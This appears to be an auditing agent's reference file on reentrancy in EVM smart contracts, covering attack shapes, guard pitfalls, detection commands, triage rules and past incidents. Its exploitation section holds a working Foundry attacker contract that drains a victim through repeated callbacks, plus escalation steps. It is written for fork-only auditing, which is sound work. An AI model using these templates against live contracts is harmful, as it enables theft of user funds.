---
name: reentrancy
description: Reentrancy in EVM contracts — classic, cross-function, cross-contract and read-only (Curve/Balancer LP price reads), callback hooks (ERC777, ERC721/1155, flash-loan and Uniswap v4 hooks), proxies, transient-storage (EIP-1153) guard pitfalls, CEI violations hidden in libraries, with a Foundry fork PoC template
---

# Reentrancy

Reentrancy is any case where an external call hands control to an attacker (or an attacker-influenced
contract) **while the protocol's state is inconsistent**, and the attacker uses that window to act on the stale
state. It is real when it moves funds (drain, double-withdraw, mint-without-pay, bad debt via inflated price) or
freezes them. It is noise when the only callee is a trusted immutable contract with no hooks, when the state
that is stale is not used by anything reachable, or when the "reentry" only lets a user act on their own balance
consistently. Read `web3/solidity_vulnerabilities` for the class table, `web3/defi_exploits` for the
price/oracle consequences, `web3/smart_contract_audit` for the fork-PoC workflow.

Related: `web3/upgradeable_proxies` (guard state in proxies), `web3/access_control_initialization` (multicall/delegatecall).

## 1. Where control leaves your contract

Every one of these is a reentry point. Enumerate them per function before reasoning about state:

| Source of control transfer | Callback the attacker gets |
|---|---|
| `addr.call{value:}("")`, `.transfer` (2300 gas, blocks most reentry but breaks on EIP-1884/Istanbul repricing), `.send` | `receive()` / `fallback()` |
| ERC777 `send`/`transfer`/`burn`, token with `tokensToSend` / `tokensReceived` (registered in ERC1820) | hook **before** balance update (`tokensToSend`) and after (`tokensReceived`) — imBTC, sBTC, Lendf.me class |
| ERC721 `safeTransferFrom` / `safeMint` / `_safeMint` | `onERC721Received` on the recipient |
| ERC1155 `safeTransferFrom`/`safeBatchTransferFrom` | `onERC1155Received`/`onERC1155BatchReceived` |
| ERC1363 `transferAndCall`, ERC677 `transferAndCall` | `onTransferReceived` / `onTokenTransfer` |
| ERC4626/ERC20 with transfer hooks (fee-on-transfer, rebasing, "callback tokens" like some bridged/LST tokens) | arbitrary code in `transfer` |
| Flash-loan callbacks (`onFlashLoan`, `executeOperation`, `uniswapV3FlashCallback`, `receiveFlashLoan`) | attacker runs code mid-protocol with borrowed funds |
| Uniswap v3 swap callbacks, v4 hooks (`beforeSwap`/`afterSwap`/`beforeAddLiquidity`...), unlock callback | hook contract chosen by pool creator = attacker |
| Pool/oracle/router address that is user-supplied or upgradeable | any code |
| `delegatecall` to user/upgradeable target | any code *with your storage* |
| ETH sent via `selfdestruct` | no callback, but forces balance (breaks `address(this).balance` accounting) |
| Governance/`execute`/`multicall`/`permit`-then-call helpers | arbitrary target |

The attacker needs a contract (to implement the callback). EOAs have no hooks — if the only reachable callee is
an EOA-controlled address, reentrancy through it is impossible unless a token/hook contract is in the path.

## 2. Reentrancy shapes

### 2.1 Classic (single function)
State update after the call:
```solidity
function withdraw(uint a) external {
    require(bal[msg.sender] >= a);
    (bool ok,) = msg.sender.call{value: a}("");   // callback re-enters withdraw
    require(ok);
    bal[msg.sender] -= a;                          // too late
}
```
Fix: checks-effects-interactions (CEI) — decrement first — and/or `nonReentrant`.

### 2.2 Cross-function
`withdraw()` is guarded, but `transfer()`/`redeem()`/`borrow()` reads the same not-yet-updated `bal`. The
callback calls the *other* function. A guard on one function protects only that function: the attacker
enters via A (guarded, lock taken) → callback → B (unguarded). Even with the same modifier on both, a guard that
is per-function (e.g. a boolean checked only in A) fails. Look for functions that read the variable the first one
updates **after** the call.

### 2.3 Cross-contract
Two contracts of the same protocol share state through calls: vault ↔ strategy, pool ↔ gauge, market ↔ controller.
Each has its own `nonReentrant` lock, so reentering from contract A into contract B is allowed, and B reads A's
half-updated state (shares minted but assets not yet moved, `totalSupply` updated before `totalAssets`, debt
recorded before collateral). Also: guard exists on the pool but the *router/periphery* that holds user balances
has none (Fei/Rari/Cream-style cToken markets: `borrow` in market X reentered to `exitMarket`/`borrow` in market Y
before X's accounting updates — the Comptroller liquidity check read stale borrows).

### 2.4 Read-only reentrancy
The vulnerable function is a `view` that an **integrator** trusts, and it is read while its own contract is
mid-update. The victim contract may itself be perfectly guarded; it is the *consumer* that is broken.

- Curve: `remove_liquidity` sends ETH (raw call) after updating pool balances but **before** burning LP tokens.
  In the callback `get_virtual_price()` = `D / totalSupply` is read with `D` already reduced and `totalSupply` not,
  so it is deflated (and for other orderings, inflated). A lender valuing LP collateral with it can be
  made to over-borrow or to liquidate healthy positions. Affects any pool that moves native ETH or an ERC777/callback
  token (stETH/ETH, ankrETH, etc.).
- Balancer v2: `exitPool` with ETH — BPT is burned before the Vault updates balances, so `getRate()` /
  `getPoolTokens()` read in the callback gives an **inflated** BPT price. Fix in Balancer: `VaultReentrancyLib.ensureNotInVaultContext(vault)` (calls a Vault function that reverts if the Vault is locked).
- Generic: any `view` function computed from two or more state variables that are updated non-atomically across an external call (`pricePerShare`, `exchangeRate`, `getReserves` before `_update`, `totalAssets`, `getVirtualPrice`, `collateralValue`).

Consumers at risk: lending markets, vaults, stablecoin minters, wrapper/LP oracles, staking pools that price LP tokens — anything that `staticcall`s a pool's view during its own transaction logic.

### 2.5 Callback-driven (ERC721/1155/777, hooks)
- `_safeMint(to, id)` in a mint function: the callback runs before the mint function finishes (e.g. before `minted[msg.sender]++`, supply cap check, or payment accounting) → mint past the cap, bypass per-wallet limit, or claim twice.
- ERC721 `safeTransferFrom` inside `claim`/`stake`/`liquidate`/`auction settle`: callback before the NFT/state is marked claimed.
- ERC1155 batch mints: `onERC1155BatchReceived` sees partial batch state.
- ERC777: `tokensToSend` runs *before* the balance decrement — a deposit that does `token.transferFrom(user, this, amt)` then credits shares can be re-entered with the contract's balance not yet increased (sBTC/imBTC Uniswap V1 and Lendf.me).
- Flash-loan callbacks: in the callback the attacker holds the pool's liquidity but the loan is not yet repaid. Any function that reads pool balance vs. accounting (`balanceOf(this)` as truth) is manipulable here (see 2.6).
- Uniswap v4: the hook address is part of the pool key and is chosen by whoever creates the pool; a protocol that integrates with *arbitrary* v4 pools treats hook callbacks as untrusted. Hooks run inside the `PoolManager.unlock` context; flash accounting means balances are settled at the end, so read-before-settle assumptions break.

### 2.6 Balance-based accounting + reentry
Vaults that compute received amount as `balanceOf(this)` after − before, or `shares = assets * supply / balanceOf(this)`, can be inflated via a reentrant `donate`/deposit in the middle of another user-triggered operation (also donation attacks, see `web3/defi_exploits`).

## 3. Guard design pitfalls (why `nonReentrant` on one function is not enough)

1. **Missing on siblings.** Every function that reads or writes the shared state and is externally callable needs the guard — including `view`s consumed by other protocols (use a read-only guard that reverts if locked: OZ `_reentrancyGuardEntered()` check in the view, or Balancer's `ensureNotInVaultContext`).
2. **Per-contract, not per-system.** Cross-contract flows need a shared lock (single entry via one contract, or a global lock like Uniswap v4's `unlock`/Balancer Vault lock).
3. **`nonReentrant` + `internal` calls.** `nonReentrant` functions calling each other revert themselves (legit DoS bug); the "fix" (removing the guard from one) opens a hole.
4. **Guard not applied on fallback/receive paths** (e.g. `receive()` credits ETH without lock while a guarded function is mid-flight).
5. **Guard scope in proxies/delegatecall.** The lock lives in the proxy's storage; two implementations behind separate proxies do not share a lock. Delegatecalled libraries/modules (diamond facets) that use their own slot or different `ReentrancyGuard` namespaces get **independent** locks. Storage-based guard in an upgradeable contract needs an initialized `_status` (OZ upgradeable `__ReentrancyGuard_init`); uninitialized `_status == 0` is a different value than `_NOT_ENTERED = 1` in old OZ versions (0.8.x ≤ 4.x guard compares to `_ENTERED` so works, but custom guards comparing to `_NOT_ENTERED` revert or skip).
6. **Gas-refund-optimized guards** that store `2`/`1` are fine; ones that `SSTORE` 0→1 inside a call with limited gas stipend can revert (2300-gas `.transfer` receivers).
7. **Reverts hide partial state.** A guard flag set in a frame that is later caught by `try/catch` is rolled back with the frame (storage and transient), so a failed inner call may re-enable reentry for the outer frame.

### Transient storage (EIP-1153, Cancun, Solidity ≥ 0.8.24 / OZ `ReentrancyGuardTransient`)
- Cleared only at **transaction end**, not call end. A guard that sets `tstore(slot,1)` and returns without clearing blocks later legitimate calls in the same tx (multicall, router sequences) → DoS; one that clears unconditionally on exit can erase an *outer* frame's lock (sibling call in a `multicall` batch) → reopen reentry.
- Writes by a `delegatecall`ed library/facet go to the caller's transient namespace: slot collisions between modules (a facet using slot `0x1` as a lock and another using `0x1` for a flag) silently overwrite with no storage-layout tool to catch it. Use hashed namespaced slots.
- Mixed migration: some functions on the old storage guard, some on the transient guard → an attacker enters via the one and calls the other, neither lock is checked.
- TSTORE is ~100 gas (warm), so a transient guard can run inside the 2300-gas stipend, unlike an SSTORE guard — code that relied on "an SSTORE-based lock would revert under stipend, so `transfer` is safe" changes meaning post-Cancun. Pre-Cancun chains/L2s lacking Cancun: opcode reverts (`invalid`), the contract is undeployable or bricked — check chain support.
- Transient-based flash accounting (v4 deltas, Euler-style) must verify "all deltas zero" at the end; an unsettled delta left by a reverted-and-caught call is the bug.

### CEI violations hidden in libraries/modifiers
The call is not in the function body: `SafeERC20.safeTransfer*` to a callback token, `Address.sendValue`, `Address.functionCall`, `_safeMint`, `ERC721._checkOnERC721Received`, `IERC3156FlashBorrower.onFlashLoan`, `Multicall` (delegatecall self), OZ `Governor.execute`, `Math` is pure. Slither's `reentrancy-*` detectors follow internal/library calls; manual review must too. Also **modifiers** that call out (`onlyWhitelisted` calling a registry whose function the attacker can influence) and **getters that are not pure** (a `view` that is actually `staticcall`ing an upgradeable oracle).

## 4. Detection

```bash
# Slither detectors (run on the rebuilt project or via sourcify-<chain>:<addr>)
slither . --detect reentrancy-eth,reentrancy-no-eth,reentrancy-benign,reentrancy-events,reentrancy-unlimited-gas
slither . --print function-summary   # who is external, who writes state after external calls
slither . --print vars-and-auth
# semgrep (if rules are available), or grep cues:
grep -rnE "\.call\{|\.call\(|safeTransfer|_safeMint|safeTransferFrom|onFlashLoan|tokensReceived|onERC1155|functionCall|sendValue" src
grep -rnE "nonReentrant|ReentrancyGuard|_status|tstore|transient" src
```

Manual: for every function, list (a) external calls, (b) state written *after* each call, (c) state read
*after* each call, (d) every other externally callable function (including views used by integrators) that reads
state touched in (b). Any hit where the attacker controls the callee or the token = candidate.

| Signal | Meaning |
|---|---|
| State write after `.call`/`safeTransfer`/`_safeMint` in the same function | classic CEI break; confirm callee is attacker-reachable |
| `nonReentrant` on `withdraw` but not on `deposit`/`transfer`/`borrow`/`liquidate`/`claim` | cross-function candidate |
| `view` returning ratio from two vars (`a/b`), pool moves ETH/callback tokens | read-only reentrancy for integrators |
| Integration reads `get_virtual_price`, `getRate`, `pricePerShare`, `getPoolTokens` of an external pool without guard check | integrator-side read-only reentrancy |
| Token whitelist includes ERC777/hook tokens, or arbitrary tokens permitted | callback tokens in scope |
| `_safeMint` before counters/limits update | mint-cap/limit bypass |
| Balance-diff accounting around external calls | donation/reentry inflates credit |
| `receive()` does work | ETH-callback re-entry on the contract itself |

**False-positive checks:** (1) Is the callee attacker-reachable? A hard-coded trusted token (USDC, WETH) has no hook; USDC/USDT have none. (2) Does the stale state actually let the attacker gain? Model the invariant: reenter and compute balances. (3) Is it admin-only? (4) Does the revert of the whole tx protect it (e.g. the final `require` re-checks the invariant)? (5) Is the "reentrant" call blocked by a guard in a *different path* you missed (shared lock)? Prove with a test, not by reading.

Invariant fuzz (Foundry/echidna/medusa): attacker handler contract implementing hooks that randomly call every external function of the target inside callbacks; invariant `totalAssets >= totalLiabilities`, `sum(balances) == totalSupply`, `protocolBalance >= sum(claims)`.

## 5. Exploitation — Foundry fork PoC

Attacker contract, minimal ETH-callback template (adapt the callee/hook):
```solidity
contract Attacker {
    IVictim v; uint256 depth;
    constructor(IVictim _v) { v = _v; }
    function attack() external payable {
        v.deposit{value: msg.value}();
        v.withdraw(msg.value);                 // enters; callback below re-enters
    }
    receive() external payable {               // or onERC721Received / tokensReceived / onFlashLoan
        if (address(v).balance >= 1 ether && depth++ < 20) v.withdraw(1 ether);
    }
}
contract PoC is Test {
    function test_reenter() public {
        vm.createSelectFork(vm.envString("RPC"), BLOCK);   // forge test --fork-url $RPC --fork-block-number N
        IVictim v = IVictim(VICTIM);
        Attacker a = new Attacker(v);
        deal(address(this), 1 ether);
        uint before_ = address(v).balance;
        a.attack{value: 1 ether}();
        assertGt(address(a).balance, 1 ether);              // profit > deposit
        emit log_named_uint("drained", before_ - address(v).balance);
    }
}
```

Read-only reentrancy PoC (Curve-style): in the callback of `pool.remove_liquidity(amount, mins, true /*use_eth*/)`
call the **victim** (lender/vault) action that reads `get_virtual_price()` — `borrow`, `liquidate`, `mint`, `deposit` —
and assert the value/borrow differs from the post-call value:
```solidity
receive() external payable {
    uint vpMid = pool.get_virtual_price();      // inconsistent
    victim.borrowAgainstLP(lp, maxBorrow(vpMid)); // over-borrow / mis-liquidate
}
// after remove_liquidity completes: vpEnd = pool.get_virtual_price(); assertTrue(vpMid != vpEnd)
```
Use `deal(address(lp), attacker, amt)` or acquire LP via the real pool on the fork; the PoC runs only on
the fork (`anvil --fork-url`), never broadcast. Flash-loan scaffolding if capital is required: Aave/Balancer
`flashLoan` → logic in callback → repay; keep the fork block fixed.

Escalation: reentry → inflate share price / mint unbacked → borrow/drain other markets; multiple reentry depths
until pool dry; combine with oracle (read-only) for bad debt; combine with `multicall` so the lock state is
shared; combine with callback tokens listed as collateral.

Vulnerable → fixed:
```solidity
// fixed: CEI + guard, and views used by integrators check lock
function withdraw(uint a) external nonReentrant { bal[msg.sender] -= a; (bool ok,) = msg.sender.call{value:a}(""); require(ok); }
function getRate() external view returns (uint) { require(!_reentrancyGuardEntered(), "locked"); return _rate(); }
```

## 6. Variants and version notes
- Solidity ≥ 0.8.24 has transient storage keywords/inline `tload/tstore` (EVM `cancun`); OZ 5.1+ ships `ReentrancyGuardTransient`. OZ 4.x `ReentrancyGuard` is storage-based (`_status` 1/2); a Cancun target is not required.
- Vyper `@nonreentrant("lock")` bug in compilers 0.2.15, 0.2.16, 0.3.0 (storage slot of the guard was mis-allocated; keys reused/removed) — the July 2023 Curve/Alchemix/JPEG'd pools; check `vyper` version in verified metadata. Fixed guards from 0.3.1.
- L2s: ETH transfer callback semantics are the same; `transfer`/`send` 2300 stipend can fail on chains with different gas (zkSync Era, Arbitrum gas model); native-ETH-as-ERC20 chains (Celo CELO/Polygon MATIC at 0x…1010) have `transfer` hooks.
- Solana/Move do not have this EVM callback shape (CPI reentrancy is bounded) — see `web3/solana_programs`.
- OpenZeppelin: `Address.sendValue` forwards all gas; `SafeERC20.safeTransfer` calls token (hook tokens). `ERC4626` virtual shares do not stop reentrancy.
- Pre-0.8 `.transfer` is not a reentrancy defense forever: gas repricing hard forks and `gasleft`-based stipends changed viability; do not accept "2300 gas stops reentry" as mitigation if the callee is a smart wallet that can be topped up via warm access lists/EIP-2930.

## 7. Tooling in Baz's sandbox
```bash
slither <path|sourcify-1:0xADDR> --detect reentrancy-eth,reentrancy-no-eth,reentrancy-benign --json r.json
slither . --print call-graph          # then inspect external-call edges
forge test --fork-url $RPC --fork-block-number N --match-test test_reenter -vvvv
forge test --match-contract Invariant --fuzz-runs 5000      # invariant handlers with a hostile callback contract
echidna . --contract Harness --config echidna.yaml          # callback-capable attacker in harness
medusa fuzz
halmos --contract Harness --function check_noReentryProfit  # bounded symbolic for small functions
cast call $POOL "get_virtual_price()(uint256)" --rpc-url $RPC --block N   # read-only inspection
cast 4byte-decode / cast sig "onFlashLoan(address,address,uint256,uint256,bytes)"
```
All reads are RPC `eth_call`s or local forks; nothing is broadcast. No missing tools identified for this class.

## 8. Proof standard and triage
- Must show profit/loss or freeze in a fork test: attacker balance up (net of deposit and fees), protocol balance down, or the invariant (`sum(shares)*price <= assets`) broken. A trace showing "re-entered" without effect is not a finding.
- Severity: direct drain / bad debt = Critical/High; read-only reentrancy needs a **real consumer** in scope with a profitable sequence (otherwise Medium/Low or "integration risk"; most programs reject theoretical reads without an in-scope consumer). Mint-cap bypass for NFT = Medium typically; griefing/DoS via guard misuse = Low/Medium.
- Common invalid reasons: callee is a trusted immutable token with no hooks (USDC, WETH); protocol only supports whitelisted non-hook tokens (and the whitelist is admin-controlled); amounts are bounded by a later check (`require(balance after >= expected)`); needs governance/admin; centralised token with blacklist; uses `transfer` and the recipient cannot be a contract that benefits; reentrant read has no in-scope consumer; known issue in prior audits; theoretical without PoC.
- Always run PoCs only on a local fork; never against live contracts.

## Tells from real findings
- Read-only reentrancy on Curve `get_virtual_price` used as collateral oracle: attacker re-enters during `remove_liquidity` (ETH callback), reads deflated/inflated price. (Sherlock Sentiment 2022-12, issue #20 by Bahurum) and ChainSecurity's disclosure/post-mortem "Curve LP Oracle Manipulation" (affected many lenders; mitigation was to call a nonReentrant Curve function before reading the price).
- Balancer view-only reentrancy via ETH `exitPool`: BPT burned before Vault balances update → inflated BPT rate, collateral over-valued. (Incident: Sentiment, 2023-04-04, ~$1M bad debt reported secondhand; fix = `ensureNotInVaultContext`.) dForce Network (Arbitrum/Optimism, Feb 2023) same read-only class on Curve LP (reported ~$3.7M, funds later returned). I could not verify loss figures against primary postmortems.
- ERC777 hook reentrancy on a lender that treated tokens as plain ERC20: `tokensToSend` runs before balance decrement; imBTC on Uniswap V1 and Lendf.me (Incident: Lendf.me, April 2020, ~$25M) — classic ERC777 CEI.
- Cross-contract cToken markets: borrow/exitMarket reentrancy against Comptroller liquidity checks with callback tokens (Incident: Cream Finance AMP/ERC777 market, Aug 2021, ~$18.8M; Rari/Fei Fuse markets, Apr 2022, ~$80M).
- Vyper compiler guard bug: `@nonreentrant` keys mis-allocated in 0.2.15/0.2.16/0.3.0 → reentrancy in Curve factory pools (Incident: Curve/Alchemix/JPEG'd/Metronome, July 2023, ~$70M).
- ERC777/ERC721 `_safeMint` callback to bypass mint caps/limits is a recurring Code4rena Medium/High on NFT sales — grep `_safeMint` and compare against where `totalSupply`/`minted[]` is updated.
- Transient-storage guard misuse (not clearing / clearing outer lock inside multicall; delegatecall slot collision) documented in audit guides (EIP-1153 security write-ups, 2024–2025) — treat as an emerging finding class on Cancun-era contracts.
